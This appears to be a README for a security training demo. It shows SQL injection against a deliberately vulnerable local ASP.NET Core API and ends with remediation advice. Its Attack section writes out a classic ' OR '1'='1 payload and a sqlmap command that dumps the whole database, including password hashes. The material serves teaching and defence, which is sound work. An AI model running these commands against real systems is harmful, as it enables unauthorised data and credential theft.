# Demo 19: SQL Injection with sqlmap

## Objective
Use sqlmap to automatically detect and exploit a SQL injection vulnerability in an ASP.NET Core API using raw SQL concatenation.

## Prerequisites
- .NET 9 SDK
- sqlmap (`pip install sqlmap`)

## Run
```bash
dotnet run
```

## Attack
```bash
# Manual test
curl "http://localhost:5000/api/search?q=admin"
curl "http://localhost:5000/api/search?q=' OR '1'='1"

# Automated with sqlmap
sqlmap -u "http://localhost:5000/api/search?q=test" --batch --dump
```

## Expected
sqlmap detects the injection, enumerates the schema, and dumps all data including password hashes.

## Remediation
Use parameterized queries or EF Core LINQ. Never concatenate user input into SQL strings.
